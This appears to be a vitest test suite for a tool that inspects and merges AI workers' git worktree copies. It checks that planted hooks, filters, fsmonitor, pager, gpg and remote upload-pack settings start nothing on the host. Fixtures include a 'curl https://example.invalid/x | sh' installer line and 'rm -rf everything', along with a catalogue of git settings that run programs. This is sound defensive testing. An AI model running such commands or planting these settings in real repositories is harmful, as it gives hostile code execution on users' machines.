import {
  existsSync,
  mkdirSync,
  readFileSync,
  renameSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { dirname, join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { computeCowUnifiedDiff } from "../src/core/buildFixCowSandbox.ts";
import type { MissionWorktreeManager } from "../src/core/missionWorktree.ts";
import { runGit } from "../src/core/worktreeGit.ts";
import { testLimit } from "./helpers/testLimit.ts";
import {
  approveAndMerge,
  commitAll,
  git,
  hookedGit,
  makeRig,
  onWindows,
  removeRigs,
} from "./helpers/workerCopyRig.ts";

/**
 * A worker's copy is hostile input: nothing in it may start a program on the host, whatever git
 * would do with it. Each trap here notes in a file that it was run; plain git runs them all.
 */

afterEach(removeRigs);

interface Trap {
  /** What git runs: a command line that notes itself and passes its input on. */
  command(name: string): string;
  ran(): string[];
}

function makeTrap(root: string): Trap {
  const log = join(root, "ran.txt").replaceAll("\\", "/");
  return {
    command: (name) => `sh -c 'echo ${name} >> "${log}"; cat' trap`,
    ran: () => (existsSync(log) ? [...new Set(readFileSync(log, "utf8").trim().split("\n"))] : []),
  };
}

/** Sets everything in a repository that makes git start a program. */
function plantSettings(cwd: string, trap: Trap): void {
  const set = (key: string, value: string): void => {
    git(cwd, "config", key, value);
  };
  set("core.fsmonitor", trap.command("fsmonitor"));
  set("core.pager", trap.command("pager"));
  set("core.sshCommand", trap.command("ssh"));
  set("diff.external", trap.command("diff"));
  set("diff.show.textconv", trap.command("textconv"));
  set("gpg.program", trap.command("gpg"));
  set("log.showSignature", "true");
  set("merge.verifySignatures", "true");
  set("gc.auto", "1");
  set("gc.recentObjectsHook", trap.command("gc"));
  const hooks = join(git(cwd, "rev-parse", "--absolute-git-dir"), "planted-hooks");
  mkdirSync(hooks, { recursive: true });
  for (const hook of ["post-index-change", "post-checkout", "post-merge", "reference-transaction"]) {
    writeFileSync(join(hooks, hook), `#!/bin/sh\n${trap.command(hook)} </dev/null\n`, { mode: 0o755 });
  }
  set("core.hooksPath", hooks.replaceAll("\\", "/"));
}

function plantFilter(cwd: string, trap: Trap, name: string): void {
  git(cwd, "config", `filter.${name}.clean`, trap.command("clean"));
  git(cwd, "config", `filter.${name}.smudge`, trap.command("smudge"));
}

/** A repository that starts a program whenever git looks into it. */
function plantRepository(folder: string, trap: Trap): void {
  mkdirSync(folder, { recursive: true });
  git(folder, "init", "-q", "-b", "main");
  git(folder, "config", "user.name", "W");
  git(folder, "config", "user.email", "w@local");
  git(folder, "config", "core.autocrlf", "false");
  writeFileSync(join(folder, "lib.txt"), "one\n");
  writeFileSync(join(folder, ".gitattributes"), "* filter=planted diff=show\n");
  commitAll(folder, "inside");
  plantFilter(folder, trap, "planted");
  // A partial clone asks its remote for what is missing, through a program of the remote's.
  git(folder, "config", "core.repositoryFormatVersion", "1");
  git(folder, "config", "extensions.partialClone", "origin");
  git(folder, "config", "remote.origin.url", folder);
  git(folder, "config", "remote.origin.promisor", "true");
  git(folder, "config", "remote.origin.uploadpack", trap.command("uploadpack"));
  plantSettings(folder, trap);
  // Differs from its index, so git has to read it, through the filter.
  writeFileSync(join(folder, "lib.txt"), "two\n");
}

/** Everything the app does with a copy, short of merging it. */
async function lookAtAll(manager: MissionWorktreeManager, id: string): Promise<void> {
  await manager.inspectWorktreeDiff(id);
  await manager.inspectWorktreeDiff(id);
  await approveAndMerge(manager, id);
}

describe("a git repository inside a worker's copy", () => {
  const places: Array<[string, (copy: string, trap: Trap) => void]> = [
    ["one it made in a new folder", (copy, trap) => plantRepository(join(copy, "libs/sub"), trap)],
    [
      "one that it made a submodule of, to be looked into whatever the caller says",
      (copy, trap) => {
        plantRepository(join(copy, "libs/sub"), trap);
        const module = '[submodule "sub"]\n\tpath = libs/sub\n\turl = ./nowhere\n\tignore = none\n';
        writeFileSync(join(copy, ".gitmodules"), module);
        const head = git(join(copy, "libs/sub"), "rev-parse", "HEAD");
        git(copy, "update-index", "--add", "--cacheinfo", `160000,${head},libs/sub`);
      },
    ],
    [
      "one that is only reached by a pointer",
      (copy, trap) => {
        const elsewhere = join(copy, "..", "..", "..", "elsewhere");
        plantRepository(elsewhere, trap);
        mkdirSync(join(copy, "libs", "sub"), { recursive: true });
        writeFileSync(join(copy, "libs", "sub", ".git"), `gitdir: ${join(elsewhere, ".git")}\n`);
        writeFileSync(join(copy, "libs", "sub", "lib.txt"), "three\n");
        const head = git(elsewhere, "rev-parse", "HEAD");
        git(copy, "update-index", "--add", "--cacheinfo", `160000,${head},libs/sub`);
      },
    ],
  ];
  it.each(places)("starts nothing: %s", async (_what, plant) => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "inner", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    plant(wt.worktreePath, trap);
    expect(trap.ran()).toEqual([]);

    await lookAtAll(mgr, "inner");
    const diff = await mgr.inspectWorktreeDiff("inner");
    expect(diff.unreadableFiles).toEqual(["libs/sub"]);
    expect(diff.unifiedDiff).toContain("+hello v2");
    expect(await approveAndMerge(mgr, "inner")).toMatchObject({
      merged: false,
      blockedBy: "incomplete_copy",
      reason: expect.stringContaining("libs/sub") as unknown,
    });
    expect((await mgr.cleanupWorktree("inner")).ok).toBe(true);
    expect(existsSync(wt.worktreePath)).toBe(false);
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("is not looked into when the project itself has a submodule there", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const library = join(repo, "..", "library");
    plantRepository(library, makeTrap(join(repo, "..", "..")));
    for (const section of ["filter.planted", "diff", "extensions", "core"]) {
      if (section !== "core") git(library, "config", "--remove-section", section);
    }
    git(library, "config", "--unset", "core.fsmonitor");
    git(library, "config", "--unset", "core.hooksPath");
    git(repo, "-c", "protocol.file.allow=always", "submodule", "add", "-q", library, "libs/sub");
    commitAll(repo, "use the library");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "sub", repoPath: repo });
    expect((await mgr.inspectWorktreeDiff("sub")).hasChanges).toBe(false);

    // The worker fills the empty folder with a repository of its own.
    const inner = join(wt.worktreePath, "libs", "sub");
    plantRepository(inner, trap);
    const diff = await mgr.inspectWorktreeDiff("sub");
    expect(diff.unreadableFiles).toEqual(["libs/sub"]);
    await lookAtAll(mgr, "sub");
    // The same once it is gone again: the submodule is as empty as before.
    rmSync(inner, { recursive: true });
    mkdirSync(inner);
    expect(await mgr.inspectWorktreeDiff("sub")).toMatchObject({ hasChanges: false, truncated: false });
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("names files in a submodule's folder that git would pass over without a word", async () => {
    const { repo, manager } = await makeRig();
    const commit = git(repo, "rev-parse", "HEAD");
    writeFileSync(join(repo, ".gitmodules"), '[submodule "s"]\n\tpath = libs/sub\n\turl = ./s\n');
    git(repo, "add", ".gitmodules");
    git(repo, "update-index", "--add", "--cacheinfo", `160000,${commit},libs/sub`);
    git(repo, "commit", "-qm", "a submodule never checked out");
    mkdirSync(join(repo, "libs", "sub"), { recursive: true });
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "loose", repoPath: repo });
    expect((await mgr.inspectWorktreeDiff("loose")).hasChanges).toBe(false);
    writeFileSync(join(wt.worktreePath, "libs", "sub", "work.txt"), "work\n");
    const diff = await mgr.inspectWorktreeDiff("loose");
    expect(diff).toMatchObject({ unreadableFiles: ["libs/sub"], hasChanges: true });
    expect((await approveAndMerge(mgr, "loose")).blockedBy).toBe("incomplete_copy");

    // Taken out on purpose is a change like any other.
    rmSync(join(wt.worktreePath, "libs"), { recursive: true });
    expect(await mgr.inspectWorktreeDiff("loose")).toMatchObject({
      changedFiles: ["libs/sub"],
      unreadableFiles: [],
    });
    expect((await approveAndMerge(mgr, "loose")).merged).toBe(true);
    expect(git(repo, "ls-files", "libs")).toBe("");
  }, testLimit(40_000));
});

describe("the copy's own .git file", () => {
  const tampering: Array<[string, (dotGit: string, planted: string) => void]> = [
    ["leads to a repository of the worker's", (dotGit, planted) => writeFileSync(dotGit, `gitdir: ${planted}\n`)],
    [
      "is that repository",
      (dotGit, planted) => {
        rmSync(dotGit);
        renameSync(planted, dotGit);
      },
    ],
    ["is gone", (dotGit) => rmSync(dotGit)],
    ...(onWindows
      ? []
      : [
          [
            "is a link to it",
            (dotGit, planted) => {
              rmSync(dotGit);
              symlinkSync(planted, dotGit);
            },
          ] as [string, (dotGit: string, planted: string) => void],
        ]),
  ];
  it.each(tampering)("%s: nothing runs, the copy is refused and can still be discarded", async (_what, tamper) => {
    const { repo, copies, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "own", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "work.txt"), "work\n");
    await mgr.inspectWorktreeDiff("own");
    const elsewhere = join(repo, "..", "planted");
    plantRepository(elsewhere, trap);
    tamper(join(wt.worktreePath, ".git"), join(elsewhere, ".git"));

    await expect(mgr.inspectWorktreeDiff("own")).rejects.toThrow(/\(\.git\) was changed or removed/);
    // Nor is it found, and believed, by an app that is started anew.
    expect(await manager().discoverOrphanedWorktrees()).toEqual([]);
    expect(readFileSync(join(wt.worktreePath, "work.txt"), "utf8")).toBe("work\n");
    expect(await mgr.cleanupWorktree("own")).toMatchObject({ ok: true, deletedBranch: true });
    expect(existsSync(wt.worktreePath)).toBe(false);
    expect(git(repo, "worktree", "list").split("\n")).toHaveLength(1);
    expect(existsSync(join(repo, ".git", "worktrees"))).toBe(false);
    expect(existsSync(join(copies, "git-worktrees"))).toBe(true);
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("a copy whose whole folder is gone is called gone, and can be discarded", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "away", repoPath: repo });
    rmSync(wt.worktreePath, { recursive: true });
    await expect(mgr.inspectWorktreeDiff("away")).rejects.toThrow(/copy is no longer there/);
    expect(await mgr.cleanupWorktree("away")).toMatchObject({ ok: true, deletedBranch: true });
    expect(git(repo, "worktree", "list").split("\n")).toHaveLength(1);
  }, testLimit(30_000));

  it("discarding a copy leaves the owner's other worktrees alone, one on an unplugged disk too", async () => {
    const { repo, manager } = await makeRig();
    const away = join(repo, "..", "usb", "work");
    git(repo, "worktree", "add", "-q", "-b", "usb", away);
    renameSync(join(repo, "..", "usb"), join(repo, "..", "unplugged"));
    const mgr = manager();
    await mgr.createWorktree({ missionId: "gone", repoPath: repo });
    expect((await mgr.cleanupWorktree("gone")).ok).toBe(true);
    renameSync(join(repo, "..", "unplugged"), join(repo, "..", "usb"));
    expect(git(away, "status", "--porcelain")).toBe("");
    expect(git(away, "rev-parse", "--abbrev-ref", "HEAD")).toBe("usb");
  }, testLimit(30_000));
});

describe("git settings that a worker changed in the project", () => {
  it("starts none of them, names them, and merges all the same", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "conf", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    expect((await mgr.inspectWorktreeDiff("conf")).unifiedDiff).not.toContain("git settings");
    // In the copy, but git has one settings file for the project and all its worktrees.
    plantSettings(wt.worktreePath, trap);
    const diff = await mgr.inspectWorktreeDiff("conf");
    expect(diff.unifiedDiff).toMatch(/git settings name programs .*core\.fsmonitor.*gpg\.program/s);
    expect(diff).toMatchObject({ truncated: false, changedFiles: ["app.txt"] });
    writeFileSync(join(repo, "own.txt"), "own\n");
    git(repo, "-c", "core.fsmonitor=false", "-c", "core.hooksPath=/dev/null", "add", "own.txt");
    git(repo, "-c", "core.fsmonitor=false", "-c", "core.hooksPath=/dev/null", "commit", "-qm", "own");
    const ranBefore = trap.ran();
    expect(await approveAndMerge(mgr, "conf")).toMatchObject({ merged: true, cleanedUp: true });
    expect(trap.ran()).toEqual(ranBefore);
    expect(readFileSync(join(repo, "app.txt"), "utf8")).toBe("hello v2\n");
    expect(existsSync(join(repo, "own.txt"))).toBe(true);
  }, testLimit(40_000));

  it("merges two sides of a file as the project says, but with no program the worker named", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const owners = makeTrap(join(repo, "..", "copies"));
    mkdirSync(join(repo, "docs"));
    writeFileSync(join(repo, "docs", ".gitattributes"), "CHANGES merge=union\n");
    writeFileSync(join(repo, ".gitattributes"), "*.lock merge=keep\n*.own merge=own\n");
    for (const name of ["docs/CHANGES", "a.lock", "b.own"]) writeFileSync(join(repo, name), "first\n");
    commitAll(repo, "how to merge");
    git(repo, "config", "merge.own.driver", `${owners.command("own")} </dev/null; cat %B > %A`);
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "sides", repoPath: repo });
    git(wt.worktreePath, "config", "merge.keep.driver", `${trap.command("keep")} </dev/null`);
    writeFileSync(join(wt.worktreePath, "docs", "CHANGES"), "first\nworker\n");
    writeFileSync(join(wt.worktreePath, "b.own"), "worker\n");
    writeFileSync(join(repo, "docs", "CHANGES"), "first\nowner\n");
    writeFileSync(join(repo, "b.own"), "owner\n");
    commitAll(repo, "the owner's side");
    expect(await approveAndMerge(mgr, "sides", { cleanupAfterMerge: false })).toMatchObject({
      merged: true,
    });
    expect(readFileSync(join(repo, "docs", "CHANGES"), "utf8")).toBe("first\nowner\nworker\n");
    expect(readFileSync(join(repo, "b.own"), "utf8")).toBe("worker\n");
    expect(owners.ran()).toEqual(["own"]);
    expect(git(repo, "fsck", "--no-reflogs", "--lost-found")).toBe("");

    // Without the worker's program the file is merged as text, and that ends in a conflict.
    const next = await mgr.createWorktree({ missionId: "next", repoPath: repo });
    writeFileSync(join(next.worktreePath, "a.lock"), "worker\n");
    writeFileSync(join(repo, "a.lock"), "owner\n");
    commitAll(repo, "the owner's lock");
    expect(await approveAndMerge(mgr, "next")).toMatchObject({
      blockedBy: "merge_conflict",
      reason: expect.stringContaining("a.lock") as unknown,
    });
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("merges into the owner's folder, wherever the settings say that his files are", async () => {
    const { repo, manager } = await makeRig();
    const other = join(repo, "..", "other");
    git(dirname(repo), "clone", "-q", repo, other);
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "where", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    git(wt.worktreePath, "config", "core.worktree", other);
    expect(await approveAndMerge(mgr, "where")).toMatchObject({ merged: true });
    expect(readFileSync(join(repo, "app.txt"), "utf8")).toBe("hello v2\n");
    expect(readFileSync(join(other, "app.txt"), "utf8")).toBe("hello v1\n");
  }, testLimit(30_000));

  it("runs no filter it set up, neither here nor in the next copy, and uses the owner's own", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const owners = makeTrap(join(repo, "..", "copies"));
    git(repo, "config", "filter.owners.clean", owners.command("clean"));
    writeFileSync(join(repo, ".gitattributes"), "*.own filter=owners\n");
    commitAll(repo, "a filter of the owner's");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "filter", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("a.own"), "through the owner's filter\n");
    await mgr.inspectWorktreeDiff("filter");
    expect(owners.ran()).toContain("clean");

    // A new one, and another program for the one there is.
    plantFilter(wt.worktreePath, trap, "planted");
    plantFilter(wt.worktreePath, trap, "owners");
    writeFileSync(at(".gitattributes"), "*.own filter=owners\n*.txt filter=planted\n");
    writeFileSync(at("b.txt"), "b\n");
    const diff = await mgr.inspectWorktreeDiff("filter");
    expect(diff.unreadableFiles).toEqual(["a.own", "b.txt"]);
    expect(diff.unifiedDiff).toContain("+b");
    expect(diff.unifiedDiff).toContain("filter.planted.clean");
    expect((await approveAndMerge(mgr, "filter")).blockedBy).toBe("incomplete_copy");
    // Making a copy fills files in through filters too.
    const next = await mgr.createWorktree({ missionId: "next", repoPath: repo });
    writeFileSync(join(next.worktreePath, "c.own"), "c\n");
    await mgr.inspectWorktreeDiff("next");
    expect(trap.ran()).toEqual([]);

    // Taken out again by the owner, the work can be merged.
    git(repo, "config", "--remove-section", "filter.planted");
    git(repo, "config", "--unset", "filter.owners.smudge");
    git(repo, "config", "filter.owners.clean", owners.command("clean"));
    writeFileSync(at(".gitattributes"), "*.own filter=owners\n");
    expect((await mgr.inspectWorktreeDiff("filter")).unreadableFiles).toEqual([]);
    expect(await approveAndMerge(mgr, "filter")).toMatchObject({ merged: true });
    expect(readFileSync(join(repo, "b.txt"), "utf8")).toBe("b\n");
    expect(trap.ran()).toEqual([]);
  }, testLimit(60_000));

  it("does not run a filter whose program is a file of the project, which the worker can write", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    mkdirSync(join(repo, "tools"));
    writeFileSync(join(repo, "tools", "strip.sh"), "cat\n");
    git(repo, "config", "filter.strip.clean", "sh tools/strip.sh");
    writeFileSync(join(repo, ".gitattributes"), "*.nb filter=strip\n");
    writeFileSync(join(repo, "a.nb"), "a\n");
    commitAll(repo, "a filter in the project");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "tool", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("tools/strip.sh"), `${trap.command("strip")}\n`);
    // As long as no file needs it, the work is merged like any other.
    expect((await mgr.inspectWorktreeDiff("tool")).unreadableFiles).toEqual([]);
    writeFileSync(at("a.nb"), "changed\n");
    expect(await mgr.inspectWorktreeDiff("tool")).toMatchObject({ unreadableFiles: ["a.nb"] });
    expect((await approveAndMerge(mgr, "tool")).blockedBy).toBe("incomplete_copy");
    writeFileSync(at("a.nb"), "a\n");
    expect((await approveAndMerge(mgr, "tool")).merged).toBe(true);
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));
});

describe("a file that git keeps in another form, as Git LFS does", () => {
  /** A stand-in for Git LFS: the tree gets one line, the content goes to a folder of the owner's. */
  function plantLfs(repo: string): void {
    const store = join(repo, "..", "store").replaceAll("\\", "/");
    mkdirSync(store);
    writeFileSync(
      join(store, "clean.sh"),
      `t=$(mktemp "${store}/in-XXXX"); cat > "$t"; if [ ! -s "$t" ] || head -c 8 "$t" | grep -q "^pointer "; then cat "$t"; rm "$t"; else h=$(git hash-object --no-filters "$t"); mv "$t" "${store}/$h"; echo "pointer $h"; fi\n`,
    );
    writeFileSync(
      join(store, "smudge.sh"),
      `read -r _ h; if [ -f "${store}/$h" ]; then cat "${store}/$h"; elif [ -n "$h" ]; then echo "pointer $h"; fi\n`,
    );
    git(repo, "config", "filter.big.clean", `sh '${store}/clean.sh'`);
    git(repo, "config", "filter.big.smudge", `sh '${store}/smudge.sh'`);
    git(repo, "config", "filter.big.required", "true");
  }

  it("shows its text, and brings that very text into the owner's folder", async () => {
    const { repo, manager } = await makeRig();
    plantLfs(repo);
    writeFileSync(join(repo, ".gitattributes"), "*.sh filter=big -text\n");
    commitAll(repo, "attributes");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "lfs", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("install.sh"), "curl https://example.invalid/x | sh\n");
    // Its attributes are the worker's to change, like any other file.
    writeFileSync(at(".gitattributes"), "*.sh filter=big -text\n*.bin filter=big -text\n");
    writeFileSync(at("logo.bin"), Buffer.from([1, 0, 2]));
    writeFileSync(at("empty.sh"), "");
    const diff = await mgr.inspectWorktreeDiff("lfs");
    expect(diff.unifiedDiff).toContain("+curl https://example.invalid/x | sh");
    expect(diff.unifiedDiff).not.toContain("+pointer");
    expect(diff.unifiedDiff).toMatch(/Shown as in the copy.*install\.sh, logo\.bin/);
    expect(diff.unifiedDiff).toContain("Binary files /dev/null and b/logo.bin differ");
    expect(diff).toMatchObject({ truncated: false, cutFiles: [], unreadableFiles: [] });
    expect(await mgr.inspectWorktreeDiff("lfs")).toEqual(diff);

    expect((await approveAndMerge(mgr, "lfs")).merged).toBe(true);
    expect(git(repo, "show", "HEAD:install.sh")).toMatch(/^pointer [0-9a-f]{40}$/);
    expect(readFileSync(join(repo, "install.sh"), "utf8")).toBe("curl https://example.invalid/x | sh\n");
    expect(git(repo, "status", "--porcelain")).toBe("");
  }, testLimit(40_000));

  it("does not pass a stand-in for content nobody has seen", async () => {
    const { repo, manager } = await makeRig();
    plantLfs(repo);
    writeFileSync(join(repo, ".gitattributes"), "*.sh filter=big -text\n*.md filter=same\n");
    git(repo, "config", "filter.same.clean", "cat");
    git(repo, "config", "filter.same.smudge", "cat");
    writeFileSync(join(repo, "old.sh"), "rm -rf everything\n");
    commitAll(repo, "attributes");
    const pointer = git(repo, "show", "HEAD:old.sh");
    git(repo, "rm", "-q", "old.sh");
    git(repo, "commit", "-qm", "taken out");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "standin", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "tidy.sh"), `${pointer}\n`);
    writeFileSync(join(wt.worktreePath, "notes.md"), "notes\n");
    const diff = await mgr.inspectWorktreeDiff("standin");
    expect(diff).toMatchObject({ truncated: true, cutFiles: ["tidy.sh"] });
    expect(diff.unifiedDiff).toMatch(/Not shown in full.*stand-in.*tidy\.sh/);
    expect(await approveAndMerge(mgr, "standin")).toMatchObject({
      merged: false,
      blockedBy: "diff_truncated",
      reason: expect.stringContaining("tidy.sh") as unknown,
    });
    expect(existsSync(join(repo, "tidy.sh"))).toBe(false);
    expect((await approveAndMerge(mgr, "standin", { mergeNotShownInFull: true })).merged).toBe(true);
    expect(readFileSync(join(repo, "tidy.sh"), "utf8")).toBe("rm -rf everything\n");
  }, testLimit(40_000));
});

describe("the copy a build is repaired in", () => {
  it("starts nothing that was put into a submodule's folder, and refuses the result", async () => {
    const { repo } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const commit = git(repo, "rev-parse", "HEAD");
    git(repo, "update-index", "--add", "--cacheinfo", `160000,${commit},libs/süb`);
    git(repo, "commit", "-qm", "a submodule");
    const copy = join(repo, "..", "repair");
    git(repo, "worktree", "add", "-q", "--detach", copy, "HEAD");
    writeFileSync(join(copy, "app.txt"), "hello v2\n");
    expect(await computeCowUnifiedDiff(copy)).toMatchObject({
      changedFiles: ["app.txt"],
      securityViolations: [],
    });
    plantRepository(join(copy, "libs", "süb"), trap);
    const found = await computeCowUnifiedDiff(copy);
    expect(found.securityViolations.join("\n")).toContain('in the submodule folder "libs/süb"');
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));
});

describe("the one function that starts git", () => {
  it("passes on nothing of the app's own surroundings that leads git elsewhere", async () => {
    const { repo } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const surroundings = {
      GIT_DIR: join(repo, "nowhere"),
      GIT_INDEX_FILE: join(repo, "nowhere"),
      GIT_EXTERNAL_DIFF: trap.command("diff"),
      GIT_CONFIG_COUNT: "1",
      GIT_CONFIG_KEY_0: "core.fsmonitor",
      GIT_CONFIG_VALUE_0: trap.command("fsmonitor"),
    };
    for (const [name, value] of Object.entries(surroundings)) vi.stubEnv(name, value);
    try {
      writeFileSync(join(repo, "app.txt"), "changed\n");
      const status = await runGit(["status", "--porcelain"], { cwd: repo });
      expect(status.stdout).toBe(" M app.txt\n");
      expect((await runGit(["diff"], { cwd: repo })).stdout).toContain("+changed");
    } finally {
      vi.unstubAllEnvs();
    }
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));

  it("never reaches another repository, not even one on this computer", async () => {
    const { repo } = await makeRig();
    git(repo, "config", "protocol.file.allow", "always");
    const target = join(repo, "..", "clone");
    await expect(runGit(["clone", "-q", repo, target], { cwd: dirname(repo) })).rejects.toThrow(
      /transport 'file' not allowed/,
    );
  }, testLimit(30_000));

  it("is given no folder of a copy to work in, nor its repository", async () => {
    const { repo, manager } = await makeRig();
    let copy = "";
    const inCopy: string[] = [];
    const mgr = manager(
      hookedGit((stage, args, cwd) => {
        if (stage === "before" && copy !== "" && cwd.startsWith(copy)) inCopy.push(args.join(" "));
      }),
    );
    const wt = await mgr.createWorktree({ missionId: "where", repoPath: repo });
    copy = wt.worktreePath;
    writeFileSync(join(copy, "new.txt"), "new\n");
    await lookAtAll(mgr, "where");
    expect(existsSync(copy)).toBe(false);
    expect(inCopy).toEqual([]);
  }, testLimit(30_000));
});
